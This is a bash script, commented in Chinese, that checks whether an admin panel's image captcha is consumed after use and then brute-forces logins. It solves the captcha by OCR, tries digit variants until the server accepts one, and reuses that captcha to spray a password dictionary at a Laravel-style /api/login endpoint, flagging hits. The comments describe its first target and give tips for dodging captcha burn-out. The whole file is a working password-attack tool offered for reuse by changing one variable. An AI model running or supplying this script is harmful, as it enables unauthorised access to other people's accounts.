#!/bin/bash
# 带图形验证码后台登录「验证码不被消费」检测 + 同验证码连续爆破
# 用法: brute2.sh <user> <pass1> [pass2 ...]
# 依赖: curl, python3, ident.py(或替换为 tesseract 解码), 环境变量 ARTEX_UA=<浏览器UA>
# 说明: 原脚本针对某 Laravel 代理后台 /api/login + /api/captcha；复用时改 BASE 即可。
# 关键纪律(见 finding#28 阴性对照)：同一会话内一旦提交过任何一个错误码，该会话验证码即被烧掉，
#   → 干净路径 = 每个会话只做「一次 OCR，然后全用它喷洒」，不要先瞎试乱码再看正确码。
UA="$ARTEX_UA"; BASE="https://TARGET"; U="$1"; shift
CJ=$(mktemp); PNG=/tmp/_bp$$.png

fetch_cap(){
  curl -s -c "$CJ" --max-time 20 -A "$UA" "$BASE/api/captcha?$RANDOM" -o "$PNG"
  XSRF=$(python3 -c "import urllib.parse;print(urllib.parse.unquote([l.split()[-1] for l in open('$CJ') if 'XSRF-TOKEN' in l][0]))" 2>/dev/null)
}

try_cap(){ # $1=captcha $2=password [$3=username] ; echo message
  curl -s -b "$CJ" --max-time 20 -A "$UA" -H "X-Requested-With: XMLHttpRequest" -H "X-XSRF-TOKEN: $XSRF" \
    --data-urlencode "username=${3:-$U}" --data-urlencode "password=$2" --data-urlencode "captcha=$1" "$BASE/api/login" \
  | python3 -c "import sys,json;print(json.load(sys.stdin).get('message',''))" 2>/dev/null
}

expand(){ # 对 4 位识别结果做每位混淆扩展
  python3 -c "
import itertools,sys
s='$1'
if len(s)!=4: print(s); sys.exit()
m={'0':'08','8':'8069','6':'65','5':'56','1':'17','7':'712','2':'27','9':'98','3':'38','4':'4'}
lists=[m.get(c,c) for c in s]
for combo in itertools.product(*lists): print(''.join(combo))
"
}

fetch_cap
BASEOCR=$(python3 ident.py "$PNG" | awk '{print $NF}')
echo "user=$U ident=$BASEOCR"

# 第一步：找到一个「验证码被接受」的码值
# 注意：这一步本身就印证了「错码会烧号」——若 expand 里先提交了错码，后续正确码也会报「验证码不正确」。
# 因此 expand 只应在 OCR 置信度不高时使用，且命中第一张目标码后立刻停止，不再提交任何其他码值。
GOOD=""
for c in $(expand "$BASEOCR"); do
  m=$(try_cap "$c" "__probe__")
  if [ "$m" != "验证码不正确" ] && [ -n "$m" ]; then GOOD="$c"; echo "CAPTCHA_OK=$c (msg=$m)"; break; fi
done
[ -z "$GOOD" ] && { echo "CAPTCHA_FAIL_ALL"; rm -f "$CJ"; exit 1; }

# 第二步：该码不被消费，直接用它连续跑字典（同一会话，多个用户名也可）
for P in "$@"; do
  r=$(curl -s -b "$CJ" --max-time 20 -A "$UA" -H "X-Requested-With: XMLHttpRequest" -H "X-XSRF-TOKEN: $XSRF" \
    --data-urlencode "username=$U" --data-urlencode "password=$P" --data-urlencode "captcha=$GOOD" "$BASE/api/login")
  msg=$(echo "$r" | python3 -c "import sys,json;print(json.load(sys.stdin).get('message',''))" 2>/dev/null)
  echo "  [$P] -> $msg"
  if [ "$msg" != "账号或密码不正确" ] && [ "$msg" != "验证码不正确" ] && [ "$msg" != "账号或密码输入错误" ]; then
    echo ">>>HIT user=$U pass=$P resp=$r"
  fi
done
rm -f "$CJ"